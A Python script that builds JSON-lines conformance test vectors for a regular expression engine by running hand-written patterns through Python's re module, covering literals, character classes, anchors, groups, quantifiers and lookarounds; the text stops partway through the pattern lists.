#!/usr/bin/env python3
"""
Generates the test vectors for the regular expression engine (crate::pyre) from Python's re.

    oracle/.venv/Scripts/python.exe -I conformance/tools/regex_vectors.py [--fuzz N --seed S --out FILE]

Without options, this writes the vector files under conformance/regex/:

    hand.jsonl      a hand-written list that covers every feature of the syntax
    refinery.jsonl  all patterns of refinery.lib.patterns against a corpus of realistic subjects
    source.jsonl    regular expression literals from the source code of refinery
    random.jsonl    random small patterns against random short subjects (fixed seed)
    big.jsonl       long subjects that require deep backtracking

With --fuzz, only a random file is written to the given path; this is for additional test runs
whose vectors are not kept.

Format: JSON lines. The first line of a file is {"subjects": [...]}, where a subject is a hex
string or {"rep": hex, "n": count} for a repeated string. Every other line is a pattern:

    {"f": feature, "name": optional, "p": hex, "fl": flags, "err": 1}        Python raises
    {"f": ..., "p": hex, "fl": flags, "g": groups, "pf": pattern.flags,
     "gi": {name: index}, "b": [battery, ...], "c": [entry, ...]}

A battery is a list of operations; an entry is [subject index, battery index, result, ...] with
one result per operation of the battery. An operation is a string:

    m[@pos[,end]]    match(subject, pos, end)      null or [lastindex or -1, start0, end0, ...]
    fm[@pos[,end]]   fullmatch(subject, pos, end)  with -1 for groups that did not match
    s[@pos[,end]]    search(subject, pos, end)
    it[@pos[,end]]   finditer(subject, pos, end)   list of match results
    sp[:n]           split(subject, n)             list of hex strings and nulls
    sub:hex[:n]      subn(template, subject, n)    [hex, count], or {"err": 1} for a bad template

A position is a number or one of n, n-1, n/2, n/3, 2n/3, where n is the length of the subject.
A result whose compact JSON text is longer than 300 characters is replaced by
{"h": crc32 of the text, "l": length of the text}.

All results are computed by Python; nothing in this file states an expected result.
"""
from __future__ import annotations

import argparse
import ast
import base64
import binascii
import codecs
import json
import multiprocessing
import random
import re
import sys
import time
import warnings
import zlib

from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent.parent
OUT = ROOT / 'conformance' / 'regex'
REFINERY = Path(r'refinery')

FLAG_LETTERS = {'i': re.I, 'm': re.M, 's': re.S, 'x': re.X, 'a': re.A}


def flags_of(letters: str) -> int:
    value = 0
    for letter in letters:
        value |= FLAG_LETTERS[letter]
    return value


# --------------------------------------------------------------------------------------------
# the oracle: runs in a separate process so that catastrophic patterns can be abandoned
# --------------------------------------------------------------------------------------------

def encode_match(m):
    if m is None:
        return None
    out = [-1 if m.lastindex is None else m.lastindex]
    for k in range(m.re.groups + 1):
        out.extend(m.span(k))
    return out


def make_subject(spec):
    if isinstance(spec, dict):
        return bytes.fromhex(spec['rep']) * spec['n']
    return bytes.fromhex(spec)


def position(text: str, n: int) -> int:
    if text == 'n':
        return n
    if text == 'n-1':
        return max(n - 1, 0)
    if text == 'n/2':
        return n // 2
    if text == 'n/3':
        return n // 3
    if text == '2n/3':
        return 2 * n // 3
    return int(text)


def parse_operation(operation: str, n: int) -> dict:
    case = {}
    if '@' in operation:
        operation, _, where = operation.partition('@')
        pos, _, end = where.partition(',')
        case['pos'] = position(pos, n)
        if end:
            case['end'] = position(end, n)
    parts = operation.split(':')
    case['op'] = parts[0]
    if parts[0] == 'sp' and len(parts) > 1:
        case['n'] = int(parts[1])
    if parts[0] == 'sub':
        case['t'] = parts[1]
        if len(parts) > 2:
            case['n'] = int(parts[2])
    return case


def pack(result):
    text = json.dumps(result, separators=(',', ':'))
    if len(text) > 300:
        return {'h': zlib.crc32(text.encode('ascii')), 'l': len(text)}
    return result


def run_op(rx, subject: bytes, operation: str):
    case = parse_operation(operation, len(subject))
    op = case['op']
    pos = case.get('pos', 0)
    end = case.get('end', sys.maxsize)
    if op == 'm':
        return encode_match(rx.match(subject, pos, end))
    if op == 'fm':
        return encode_match(rx.fullmatch(subject, pos, end))
    if op == 's':
        return encode_match(rx.search(subject, pos, end))
    if op == 'it':
        return [encode_match(m) for m in rx.finditer(subject, pos, end)]
    if op == 'sp':
        return [None if piece is None else piece.hex() for piece in rx.split(subject, case.get('n', 0))]
    if op == 'sub':
        try:
            result, count = rx.subn(bytes.fromhex(case['t']), subject, case.get('n', 0))
        except (re.error, IndexError):
            return {'err': 1}
        return [result.hex(), count]
    raise ValueError(op)


def compile_info(pattern: bytes, flags: int):
    with warnings.catch_warnings():
        warnings.simplefilter('ignore')
        try:
            rx = re.compile(pattern, flags)
        except (re.error, OverflowError, RecursionError, ValueError):
            return None
    return rx


def worker(conn):
    warnings.simplefilter('ignore')
    cache = {}
    while True:
        task = conn.recv()
        if task is None:
            break
        pattern, flags, subject, cases = task
        key = (pattern, flags)
        if key not in cache:
            if len(cache) > 500:
                cache.clear()
            cache[key] = compile_info(pattern, flags)
        rx = cache[key]
        if rx is None:
            conn.send('error')
            continue
        if subject is None:
            conn.send({'g': rx.groups, 'pf': rx.flags, 'gi': dict(rx.groupindex)})
            continue
        subject = make_subject(subject)
        results = []
        times = []
        for case in cases:
            start = time.perf_counter()
            try:
                results.append(pack(run_op(rx, subject, case)))
            except Exception as E:
                results.append({'exc': type(E).__name__})
            times.append(time.perf_counter() - start)
        conn.send((results, times))


class Oracle:
    def __init__(self, timeout: float):
        self.timeout = timeout
        self.context = multiprocessing.get_context('spawn')
        self.start()

    def start(self):
        self.conn, child = self.context.Pipe()
        self.proc = self.context.Process(target=worker, args=(child,), daemon=True)
        self.proc.start()

    def call(self, task):
        self.conn.send(task)
        if self.conn.poll(self.timeout):
            return self.conn.recv()
        self.proc.terminate()
        self.proc.join()
        self.start()
        return 'timeout'

    def close(self):
        try:
            self.conn.send(None)
            self.proc.join(2)
        except Exception:
            pass
        if self.proc.is_alive():
            self.proc.terminate()


class Writer:
    """
    Collects the subjects and the pattern lines of one vector file.
    """
    def __init__(self, oracle: Oracle, slow_threshold: float = 0.5):
        self.oracle = oracle
        self.subjects = []
        self.index = {}
        self.lines = []
        self.slow = []
        self.slow_threshold = slow_threshold
        self.count = 0

    def subject(self, data) -> int:
        spec = data if isinstance(data, dict) else data.hex()
        key = json.dumps(spec, sort_keys=True)
        if key not in self.index:
            self.index[key] = len(self.subjects)
            self.subjects.append(spec)
        return self.index[key]

    def add(self, feature: str, pattern: bytes, flags: int, plan, name: str | None = None):
        """
        The plan is a list of (subject, cases); the cases are filled in with their results.
        """
        line = {'f': feature, 'p': pattern.hex(), 'fl': flags}
        if name:
            line['name'] = name
        info = self.oracle.call((pattern, flags, None, None))
        if info == 'error':
            line['err'] = 1
            self.lines.append(line)
            self.count += 1
            return False
        if info == 'timeout':
            self.slow.append((feature, name, pattern, None, 'compile'))
            return None
        line.update(info)
        batteries = []
        out = []
        cases = 0
        for subject, full, reduced in plan:
            spec = subject if isinstance(subject, dict) else subject.hex()
            battery = full
            if reduced is not None:
                # nothing but the search is interesting when the pattern is not found at all
                answer = self.oracle.call((pattern, flags, spec, ['s']))
                if answer == 'timeout':
                    self.slow.append((feature, name, pattern, subject, 'timeout'))
                    continue
                if answer[0][0] is None:
                    battery = reduced
            answer = self.oracle.call((pattern, flags, spec, battery))
            if answer == 'timeout':
                # keep the operations that do finish
                kept = []
                results = []
                times = []
                for operation in battery:
                    answer = self.oracle.call((pattern, flags, spec, [operation]))
                    if answer == 'timeout':
                        self.slow.append((feature, name, pattern, subject, F'timeout of {operation}'))
                        continue
                    kept.append(operation)
                    results.extend(answer[0])
                    times.extend(answer[1])
                if not kept:
                    continue
                battery = kept
                times = [0]
            else:
                results, times = answer
            if sum(times) > self.slow_threshold:
                self.slow.append((feature, name, pattern, subject, '%.2fs' % sum(times)))
                if self.slow_threshold < 0.2:
                    continue
            if any(isinstance(result, dict) and 'exc' in result for result in results):
                self.slow.append((feature, name, pattern, subject, 'exception'))
                continue
            if battery not in batteries:
                batteries.append(battery)
            out.append([self.subject(subject), batteries.index(battery)] + results)
            cases += len(results)
        line['b'] = batteries
        line['c'] = out
        self.lines.append(line)
        self.count += cases or 1
        return True

    def write(self, path: Path):
        path.parent.mkdir(parents=True, exist_ok=True)
        with path.open('w', encoding='ascii', newline='\n') as stream:
            stream.write(json.dumps({'subjects': self.subjects}, separators=(',', ':')))
            stream.write('\n')
            for line in self.lines:
                stream.write(json.dumps(line, separators=(',', ':')))
                stream.write('\n')
        print(F'{path.name}: {len(self.lines)} patterns, {self.count} cases, {path.stat().st_size} bytes')
        for feature, name, pattern, subject, what in self.slow[:40]:
            shown = None if subject is None else (subject if isinstance(subject, dict) else subject[:60])
            print(F'  slow ({what}): {feature} {name or pattern[:80]!r} on {shown!r}')


def battery(templates=None, light: bool = False, extra: bool = False):
    """
    The standard lists of operations for a subject: the full one, and the one that is used when
    the pattern is not found in the subject.
    """
    if light:
        return ['m', 'fm', 's', 'it'], None
    # match, fullmatch and finditer cannot find anything if search does not
    reduced = ['s', 's@0,n-1', 'it@1,n-1']
    full = ['m', 'fm', 's', 'it', 's@0,n-1', 'fm@1,n-1', 'it@1,n-1', 'sp', 'sub:' + b'<\\g<0>>'.hex()]
    if extra:
        full += ['sp:2', 'sub:2d:1', 's@1', 'm@1', 'm@2,1', 's@n,n', 'it@n/2', 'fm@0,n-1']
    for template in templates or ():
        full.append('sub:' + template.hex())
    return full, reduced


# --------------------------------------------------------------------------------------------
# (1) hand-written cases
# --------------------------------------------------------------------------------------------

TEMPLATES = [
    rb'\1', rb'[\g<1>]', rb'\g<0>\g<0>', rb'\0', rb'\01', rb'\10', rb'\101', rb'\n\t\\\r\a\f\v\b',
    rb'\q', rb'\g<', rb'\g<>', rb'\g<x>', rb'\g<1a>', rb'\g<99>', rb'\2', rb'\\1', rb'\g<-1>',
    rb'a\\', rb'\&', rb'\x41', rb'\8', rb'\18', rb'\1\g<1>0', rb'\g<1>0', rb'\400', rb'\377',
    rb'\g<01>', rb'\g<+1>', rb'\g<n>', rb'\g<1', rb'\g1', rb'\.', rb'\ ', rb'\00', rb'\0001',
    rb'\08', rb'\1a', rb'x\g<2>y', rb'\3', rb'', rb'plain', rb'\g< 1>', rb'\g<1 >', rb'\g<_>',
    rb'\777', rb'\119', rb'\11', rb'\g<0', rb'\N', rb'\d', rb'\"',
]

S_WORDS = [b'', b'a', b'ab', b'abc', b'aab', b'ba', b'xabcabcx', b'aaa', b'aBc', b'a\nb\n', b'\n', b'a b', b'ac', b'b',
           b'aa', b'cab']


def H(feature, patterns, subjects=None, flags='', **kw):
    return [(feature, p, flags_of(flags), subjects if subjects is not None else S_WORDS, kw) for p in patterns]


def hand_cases():
    cases = []
    cases += H('literal', [
        rb'abc', rb'a\.b\*c', rb'\x41\x62', rb'\101\0\08', rb'\0', rb'\377', rb'\400', rb'\a\f\n\r\t\v\\',
        rb'\e', rb'\_', rb'\ ', rb'\%', rb'\x4', rb'\xZZ', rb'\x', rb'{', rb'a{', rb'a{1', rb'a{1,', rb'a{,}',
        rb'a{,2}', rb'a{2}', rb'a{2,1}', rb'}', rb']', rb'a{}', rb'x{1,2}{3}', rb'\1', rb'(a)\1', rb'(a)\2',
        rb'(a)\01', rb'(a)\10', rb'(a)\101', rb'(a)\18', rb'\07', rb'\08', rb'\8', rb'\00', rb'\000', rb'\0000',
        rb'\777', rb'\N', rb'\u0041', rb'\U00000041', rb'\z', rb'\Q', rb'\-', rb'\/', rb'\"', rb'a{1}{2}',
        rb'a{1,2', rb'a{a}', rb'a{1,a}', rb'a{ 1}', rb'a{1 }', rb'a{-1}', rb'{1}', rb'{,}', rb'a{1}?', rb'a{01,02}',
        rb'\xe4\xf6', rb'\\', rb'\\\\', rb'a\\b', rb'ab\\', b'\\', b'a\\', rb'\\x41', rb'\o', rb'\c', rb'\g<1>',
        rb'\k<a>', rb'\p{L}', rb'\X', rb'\R', rb'\h', rb'\G', rb'\K', rb'\E', rb'\l',
    ], [b'abc', b'xabcabc', b'a.b*c', b'Ab', b'A\x008', b'\x00', b'\xff', b'\x07\x0c\n\r\t\x0b\\', b'_ %', b'{', b'a{',
        b'a{1', b'a{1,', b'a{,}', b'aa', b'aaa', b'}]', b'a{}', b'aa', b'aaA', b'a\x08', b'\x07', b'\x008', b'8', b'\x00\x000',
        b'\xe4\xf6', b'\\', b'\\\\', b'a\\b', b'-/"', b'\\x41', b'a{a}', b'a{ 1}', b'a{1}', b''])
    cases += H('class', [
        rb'[abc]+', rb'[^abc]+', rb'[a-c]+', rb'[]a]+', rb'[^]a]+', rb'[a\]]+', rb'[a-]+', rb'[-a]+', rb'[a\-c]+',
        rb'[\d-x]', rb'[a-\d]', rb'[z-a]', rb'[\w]+', rb'[\W\d]+', rb'[\s\S]', rb'[\b]', rb'[\x00-\x1f]+',
        rb'[\000-\037]+', rb'[\8]', rb'[\A]', rb'[', rb'[a', rb'[]', rb'[^]', rb'[[a]', rb'[a&&b]', rb'[a--b]',
        rb'[+--]+', rb'[\n]', rb'[.]', rb'[*+?{}()|^$]+', rb'[^\n]+', rb'[A-z]+', rb'[\x80-\xff]+', rb'[a-a]',
        rb'[\D]+', rb'[\S]+', rb'[^\w]+', rb'[^\W]+', rb'[^\d\s]+', rb'[\w-]+', rb'[-\w]+', rb'[\w-a]', rb'[a-b-c]+',
        rb'[\]]', rb'[\[]', rb'[^^]+', rb'[\^a]+', rb'[a^]+', rb'[\x41-\x43]+', rb'[\101-\103]+', rb'[\400]',
        rb'[\xg]', rb'[\x4]', rb'[a-\x63]+', rb'[\x61-c]+', rb'[\t-\r]+', rb'[\0]', rb'[\08]+', rb'[\1]+', rb'[\18]',
        rb'[\e]', rb'[\.]', rb'[a\]', rb'[\\]+', rb'[a-\\]+', rb'[\\-a]+', rb'[]-a]+', rb'[!--]+', rb'[--/]+',
        rb'[a-]]', rb'[]]+', rb'[^]]+', rb'[]-]+', rb'[||]', rb'[~~]', rb'[a|b]+', rb'[(a)]+', rb'[a-c][^a-c]',
        rb'[aa]', rb'[^aa]', rb'[a]', rb'[^a]', rb'[\x61]', rb'[^\x61]', rb'[\d]', rb'[^\d]', rb'[ab]|[cd]',
        rb'a|[bc]|d', rb'[^a]|b', rb'a|[^b]', rb'\d|\s', rb'[\d\D]+', rb'\w+', rb'\W+', rb'\d+', rb'\D+',
        rb'\s+', rb'\S+', rb'[\v\f]', rb'[\a]', rb'[\r\n]+',
    ], [b'abc', b'cbaxyz', b']a]', b'a-c', b'a-', b'x9_ -', b'\x00\x01\x1f ', b'\x08', b'[a', b'a&b', b'+,-', b'\n', b'.',
        b'*+?{}()|^$', b'ab\ncd', b'AZ[\\]^_`az', b'\x80\xff\x7f', b'a', b'', b'12 ab\t\n_', b'ABC', b'\t\n\x0b\x0c\r ',
        b'\x008', b'\\', b'\\a]', b'!"#$%&\'()*+,-./', b'a|b', b'(a)', b'ad', b'^a', b'd', b'\x1c\x1d\x1e\x1f\x85\xa0'])
    cases += H('class-ignorecase', [
        rb'[a-c]+', rb'[^a]+', rb'[^ab]+', rb'[Z-a]+', rb'[\x41-\x5a]+', rb'[k]', rb'\xe4', rb'[\xe0-\xff]+',
        rb'[A-Z]+', rb'[^A-Z]+', rb'[a-z0-9]+', rb'[^\W_]+', rb'[\W]+', rb'[X-c]+', rb'[^X-c]+', rb'[@-[]+', rb'[`-{]+',
        rb'[^@-[]+', rb'a', rb'A', rb'[^A]', rb'[aB]+', rb'k|K', rb'[\d]+', rb'[a]', rb'[A]', rb'ss', rb'\x4b',
        rb'[\x4b]', rb'[^\x4b]+', rb'[I-J]+', rb'[i-j]+', rb'.[a-z]',
    ], [b'ABCabc', b'aAbB', b'Zz[\\]^_`aA', b'kK', b'\xc4\xe4', b'\xc0\xe0\xff\xdf', b'@AZ[`az{', b'XYZxyz', b'09azAZ_',
        b'', b'sS', b'IiJj', b'\x4b\x6b', b'-a'], flags='i')
    cases += H('dot', [rb'.+', rb'a.c', rb'.', rb'.*', rb'.*?', rb'..', rb'.\n', rb'\n.', rb'(?s:.)+', rb'(?-s:.)+',
                       rb'.{2}', rb'.*a', rb'.*?a', rb'a.*', rb'a.*?', rb'.+?', rb'(.)(.)', rb'(.*)(.*)', rb'(.*?)(.*)',
                       rb'(.*)(.*?)', rb'(.+)(.+)', rb'.*$', rb'.*\Z', rb'^.*$'],
               [b'ab\ncd', b'a\nc', b'abc', b'\n', b'', b'\n\n', b'a', b'aaa\n', b'\r\n', b'\x00\xff'])
    cases += H('dot', [rb'.+', rb'a.c', rb'.', rb'.*', rb'.*?', rb'..', rb'(?-s:.)+', rb'.*a', rb'(.*)(.*)', rb'^.*$'],
               [b'ab\ncd', b'a\nc', b'abc', b'\n', b'', b'\n\n', b'a'], flags='s')
    cases += H('anchor', [
        rb'^a', rb'a$', rb'^', rb'$', rb'\Aa', rb'a\Z', rb'\A', rb'\Z', rb'\b\w+\b', rb'\B', rb'\b', rb'^*', rb'$*',
        rb'\b*', rb'(?:^)*a', rb'^+', rb'^$', rb'^\w+$', rb'\Ba', rb'a\B', rb'\ba', rb'a\b', rb'\b\b', rb'^^a', rb'a$$',
        rb'$^', rb'$a', rb'a^', rb'\Z\A', rb'\A\Z', rb'a$\n', rb'$\n', rb'\n$', rb'\n^', rb'^\n', rb'(?m)^', rb'(?m)$',
        rb'(?m)^a', rb'(?m)a$', rb'(?m)^$', rb'(?m)^\w+$', rb'(?m)\A', rb'(?m)\Z', rb'(?m)$\n^', rb'x*$', rb'x*^',
        rb'(?:$|a)+', rb'(?:^|a)+', rb'(?:\b|a)+', rb'(^)*', rb'($)*', rb'(\b)+', rb'(^a|b)+', rb'\B\w\B', rb'\b.\b',
        rb'(?m)^.*$', rb'(?m)^.*?$', rb'(?ms)^.*$', rb'(?ms)^.*?$', rb'(?m:^)a', rb'(?m:$)', rb'\w\b\w', rb'\W\b\w',
        rb'^a|^b', rb'a$|b$', rb'^(?:a|b)$', rb'(?m)(?:^a$\n?)+', rb'\Aa\Z', rb'^\Z', rb'\A$',
    ], [b'a', b'a\n', b'a\n\n', b'ba', b'ab\ncd\n', b'a\nb\n', b'', b'\n', b'a b', b' a ', b'a_b-c', b'aa', b'\na', b'a\nb',
        b'\n\n', b'b\na\nb', b'-', b'--', b'a-', b'-a', b'a\n\nb', b'\na\n'])
    cases += H('group', [
        rb'(a)(b)?(c)', rb'(?P<x>a)(?P<y>b)?', rb'(?P<x>a)(?P=x)', rb'(?P<x>a)(?P<x>b)', rb'(?P<1a>a)', rb'(?P<a',
        rb'(?P=a)', rb'(?P>a)', rb'(?P<>a)', rb'()', rb'(?:)', rb'(', rb')', rb'a)', rb'(?', rb'(?z)', rb'(?#comment)a',
        rb'(?#unterminated', rb'a(?#c)*', rb'(?#c)*', rb'((a))', rb'((a)(b))', rb'(a(b(c)))', rb'(?:a(b))', rb'(a)(?:b)(c)',
        rb'(?P<a_1>a)', rb'(?P<_>a)', rb'(?P<a b>a)', rb'(?P<a-b>a)', rb'(?P<\x61>a)', rb'(?P<a>a)(?P=b)', rb'(?P<a>(?P=a))',
        rb'(?P<a>a)(?P<b>b)(?P=b)(?P=a)', rb'(?P', rb'(?P<', rb'(?P=', rb'(?P<a>', rb'(?P=a', rb'(?Px)', rb'(a', rb'(a))',
        rb'(?:a', rb'(?#)', rb'(?#))', rb'(?#\))a', rb'(?#()a', rb'(?:a)(b)', rb'(a)(b)(c)(d)(e)(f)(g)(h)(i)(j)\10',
        rb'(a)(b)(c)(d)(e)(f)(g)(h)(i)(j)(k)\11', rb'(?P<n>a)|(?P<m>b)', rb'(a)|(b)|(c)', rb'(?:(a)|(b)|(c))+',
        rb'(\()', rb'(?:\))', rb'(?<a>a)', rb"(?'a'a)", rb'(?|a)', rb'(?&a)', rb'(?R)', rb'(?1)', rb'(?+1)', rb'(?^)',
        rb'(*)', rb'(+)', rb'(?*)', rb'(?P<a>a)(?P<A>b)', rb'(?P<class>a)', rb'(?P<a1>)', rb'(?P<n>)|x',
    ], templates=[rb'[\1|\g<2>]'])
    cases += H('alternation', [
        rb'a|ab', rb'ab|a', rb'|a', rb'a|', rb'a||b', rb'(a|b)*c', rb'(?:a|b|c)+', rb'(a)|b', rb'(a)|(b)',
        rb'(?:(a)|(b))+', rb'(?:(a)|b)*', rb'(?:a(x)|ab)c', rb'a|b|c', rb'ab|ac|ad', rb'abc|abd|ab', rb'(?:ab|ac)d',
        rb'a(?:b|c)', rb'(?:a|b)(?:c|d)', rb'(ab|a)(bc|c)?', rb'(a|ab)(c|bcd)(d*)', rb'(a+|b+)*', rb'(a+|b+)+c',
        rb'(?:a|ab)(?:c|bcd)', rb'x*|a', rb'a|x*', rb'(|a)', rb'(a|)', rb'(|)', rb'||', rb'|', rb'(?:|a)b', rb'(?:a|)b',
        rb'ab|ab', rb'(ab|ab)', rb'[ab]|a', rb'a|[ab]', rb'a|\w', rb'(?:a|\w)b', rb'(?:ab|a\w)c', rb'^a|b$', rb'^(?:a|b)',
        rb'(a)b|(a)c', rb'(?:(a)b|(a)c)', rb'(?:a|b)|c', rb'a|(?:b|c)', rb'(?:(a)|b)|(c)', rb'.|a', rb'a|.',
        rb'aa|a', rb'a|aa', rb'(aa|a)*', rb'(a|aa)*', rb'(a|aa)*b', rb'(a|aa)+?b', rb'(?:aa|a)*?$', rb'(a|b|)+c',
        rb'\w+|a', rb'(?:a|b)*+', rb'(?:a|ab)*+c', rb'(?>a|ab)c',
    ], S_WORDS + [b'abcd', b'abd', b'acd', b'abbcd', b'aaab', b'aabb', b'abcbcd'])
    cases += H('capture', [
        rb'(a)*', rb'(a*)*', rb'(a*)+', rb'(a|b)*?c', rb'((a)|b)+', rb'(?:(a)|(b))*', rb'(a)?(?:(b)|c)\1',
        rb'(?:(a)x|ay)', rb'(?:(?:(a)b)|a(c))', rb'((a)|(b))*?c', rb'(?:(a)|b)\1', rb'(a)|b\1', rb'(a)?\1b',
        rb'(?=(a))ab', rb'(?!(a)b)a', rb'(?:(?=(a))|b)+', rb'(?:(a)|(b)|(c))+', rb'(a+)+b', rb'(?:(a)(?!b))*',
        rb'(a)(?:(?=(b))|c)*', rb'(?:(a)|(b))*?c', rb'(?:(a)b)*', rb'(?:(a)b)*a', rb'(?:(a)b|c)*a', rb'((a)b)*a',
        rb'(a(b)?)+', rb'(a(b)?)*', rb'(?:a(b)?)+', rb'(?:a(b)?)+?c', rb'(?:(a)|(b))(?:(a)|(b))', rb'(a)?(b)?(c)?',
        rb'(?:(a)?b)+', rb'(?:(a)?(b)?)+', rb'(?:(a)?(b)?)*c', rb'((a)?(b)?)*', rb'(?:(a)|(b)c)+', rb'(?:(a)c|(a)b)+',
        rb'(?:(a)(b)?c)*', rb'(a(?:(b)|c))*', rb'(?:(a)|(?:(b)|(c)))*', rb'(?:(?:(a)|(b))|(c))*d',
        rb'(a)*?b', rb'(a)+?b', rb'(a)??b', rb'(a)?+b', rb'(a)*+b', rb'(a){2}', rb'(a){1,2}?', rb'(?:(a){2})*',
        rb'(?:(a)|b){2}', rb'(?:(a)|b){2,}', rb'(?:(a)|(b)){3}', rb'(?:(a)|b)*?c', rb'(?:(a)|b)+?c',
        rb'(?:(a)|b)*+c', rb'(?>(a)|b)*c', rb'(?:(a)(?:(b)|c))*', rb'(?:(a)(?=(b)))+', rb'(?:(a)(?!(c)))+',
        rb'(?:(?!(a)b)\w)+', rb'(?:(?=(\w))\w)+', rb'(?:(?<=(a))b)+', rb'(?:a(?<=(a)))+', rb'(?:(a)|(?=(b)))+',
        rb'(a)(?:b|(c))*', rb'(?:(a)|())+', rb'(?:()|(a))+', rb'(?:(a)|()|(b))+', rb'(()|a)+', rb'((a)|())+',
        rb'(?:(a)?)+', rb'(?:(a)*)+', rb'(?:(a)*)*', rb'(?:(a)+)*', rb'(?:(a)*?)*', rb'(?:(a)*?)+b',
        rb'(a*)*b', rb'(a*)+b', rb'(a*?)*b', rb'(a*?)+b', rb'(a??)*b', rb'(a?)*?b', rb'(a|b)*', rb'(a|b)+?',
        rb'(?:(a)|(b))*(?:(c)|(d))*', rb'(?:(?:(a)|b)*c)*', rb'(?:(a)|b(c))*', rb'(?:(a)|b(?:(c)|d))*',
        rb'((a)|(b))+\2', rb'((a)|(b))+\3', rb'(?:(a)|(b))+\1', rb'(?:(a)|(b))+\2', rb'(a)?(?:b|\1)c',
        rb'(?:(a)|(b)|(c)){2}', rb'(?:(a)(b)?)+', rb'(?:(a)(b)?)+?c', rb'(?:(a)(b)?){2}', rb'(a)(?:b(c)?)*',
        rb'(?:(b)|(a))*?c', rb'(?:(b)c|(b)|(a))*', rb'(?:(a)b|(a)c)*', rb'(?:(a)b|(a))*', rb'(?:x(a)|(a))*',
        rb'(?:(a)|b)(?:(c)|d)*', rb'(?:(a)|(a)b)c', rb'(?:(a)b|(a))c', rb'(?:(ab)|a)(?:b(c)|bc)',
    ], [b'', b'a', b'ab', b'abc', b'aab', b'ba', b'aaa', b'ac', b'b', b'aa', b'abac', b'abcabd', b'abb', b'ababab', b'bca',
        b'acab', b'abcd', b'bcac', b'acb', b'aabbc', b'bac', b'aaaab', b'baab', b'aba'], templates=[rb'[\1|\2]'])
    cases += H('quantifier', [
        rb'a*', rb'a+', rb'a?', rb'a{2,3}', rb'a*?', rb'a+?', rb'a??', rb'a{2,3}?', rb'a*+', rb'a++', rb'a?+',
        rb'a{2,3}+', rb'a*+a', rb'(?:ab)*+a', rb'(?:ab)*', rb'(?:ab)+?', rb'(?:ab){2}', rb'(?:a|ab)*+b', rb'a**',
        rb'a*??', rb'a+*', rb'*', rb'a{0}', rb'a{0,0}b', rb'(?:){3}', rb'(?:a?){3}', rb'(a?)*', rb'(a?)+?b',
        rb'(?:a*)*', rb'(?:a*)+b', rb'(?:|a)*', rb'(?:a|)*', rb'(?:a|)+b', rb'(|a)+', rb'(a|)+', rb'a{4294967295}',
        rb'a{4294967294}', rb'a{1,4294967294}', rb'a{4294967296}', rb'a{99999999999999999999}', rb'.*?x', rb'.*x',
        rb'[ab]*?b$', rb'+', rb'?', rb'a?*', rb'a?{2}', rb'a++', rb'a+++', rb'a*+*', rb'a?+?', rb'a{2}+', rb'a{2}*',
        rb'(?:a{2})*', rb'(?:a{2}){2}', rb'(?:a+)+', rb'(?:a+)*', rb'(?:a*)+', rb'(?:a?)*', rb'(?:a?)+', rb'(?:a+)?',
        rb'(?:a*)?', rb'(?:a+?)+', rb'(?:a+?)*', rb'(?:a*?)+', rb'(?:a*?)*', rb'(?:a??)+', rb'(?:a??)*', rb'(?:a+)+?',
        rb'(?:a*)*?', rb'(?:a+)++', rb'(?:a*)*+', rb'(?:a++)+', rb'(?:a*+)*', rb'(?:a?+)*', rb'(?:a++)*+',
        rb'a{1,}', rb'a{0,}', rb'a{0,1}', rb'a{1,1}', rb'a{2,}?', rb'a{,2}?', rb'a{2,}+', rb'a{,2}+b', rb'a{3}',
        rb'(?:ab){1,2}', rb'(?:ab){1,2}?', rb'(?:ab){1,2}+', rb'(?:ab){0}', rb'(?:ab){0,1}c', rb'(ab){2,}',
        rb'(?:a|b){2}', rb'(?:a|b){2,3}?', rb'[ab]{2,3}', rb'[ab]{2,3}?b', rb'.{2,3}', rb'.{2,3}?', rb'\w{2}',
        rb'a*b', rb'a*?b', rb'a*+b', rb'a+b', rb'a+?b', rb'a++b', rb'a?b', rb'a??b', rb'a?+b', rb'a*a', rb'a*?a',
        rb'a+a', rb'a+?a', rb'a++a', rb'a?a', rb'a??a', rb'a?+a', rb'a{2}a', rb'a{1,2}a', rb'a{1,2}?a', rb'a{1,2}+a',
        rb'(?:ab)*ab', rb'(?:ab)*?ab', rb'(?:ab)*+ab', rb'(?:ab)+ab', rb'(?:ab)?ab', rb'(?:ab)?+ab', rb'x*', rb'x*?',
        rb'x*+', rb'x?', rb'x??', rb'x?+', rb'(?:x*)*', rb'(?:x?)+', rb'(x*)*', rb'(x?)+', rb'(x*)+a', rb'(x*)*?a',
        rb'(?:a(?:b)*)*', rb'(?:a(?:b)*)+?$', rb'(?:a*b*)*', rb'(?:a*b*)+', rb'(?:a*b*)*c', rb'(?:a*|b)*', rb'(?:a|b*)*',
        rb'(?:a*b?)*$', rb'(a*b?)*', rb'(a*)(b?)*', rb'(?:(a*)b?)*', rb'(a*?b??)*', rb'(?:a{0,2}){0,2}', rb'(?:a{1,2}){1,2}',
        rb'(a{1,2}){1,2}?', rb'(?:a{2}|a)+', rb'(?:a|a{2})+$', rb'(?:a{2}|a)+?$',
    ], [b'', b'a', b'ab', b'aab', b'ba', b'aaa', b'b', b'aa', b'aaaa', b'aaaaa', b'ababab', b'abababc', b'baaab', b'ax',
        b'abx', b'aabbab'])
    cases += H('atomic', [
        rb'(?>a+)a', rb'(?>a|ab)c', rb'(?>(a)|b)+', rb'(?>a*)*', rb'(?>a)', rb'(?>)', rb'(?>a|b)+', rb'(?>a*)b',
        rb'(?>a+?)b', rb'(?>a??)b', rb'(?>ab|a)b', rb'(?>a|ab)b', rb'(?>(a+))b', rb'((?>a+))a?', rb'(?>a(?>b)*)c',
        rb'(?>(?:a|b)*)c', rb'(?>(?:a|b)*?)c', rb'(?>.*)', rb'(?>.*)c', rb'(?>.*?)c', rb'a(?>b|bc)c', rb'(?>a)*',
        rb'(?>a)*+', rb'(?>a)+?', rb'(?>a?)+', rb'(?>a*)+', rb'(?>(a)*)', rb'(?>(a)|(b))*', rb'(?>(?=(a))a)+',
        rb'(?>a', rb'(?>', rb'(?>a)|b', rb'(?:(?>a)|b)+', rb'(?>a|b){2}', rb'(?>(a)|b){2}\1', rb'(?>^a)', rb'(?>a$)',
        rb'(?>\b)a', rb'x(?>a*)a|xa', rb'(?>x*)', rb'(?>x*)a', rb'(?>(?>a))', rb'(?>a(?>a(?>a)?)?)a',
    ], S_WORDS + [b'aaaa', b'abcc', b'abc', b'abbc', b'xaa', b'xa', b'babc'])
    cases += H('lookaround', [
        rb'a(?=b)', rb'a(?!b)', rb'(?<=a)b', rb'(?<!a)b', rb'(?<=ab|cd)e', rb'(?<=a|bc)', rb'(?<=a*)', rb'(?<=a{2})b',
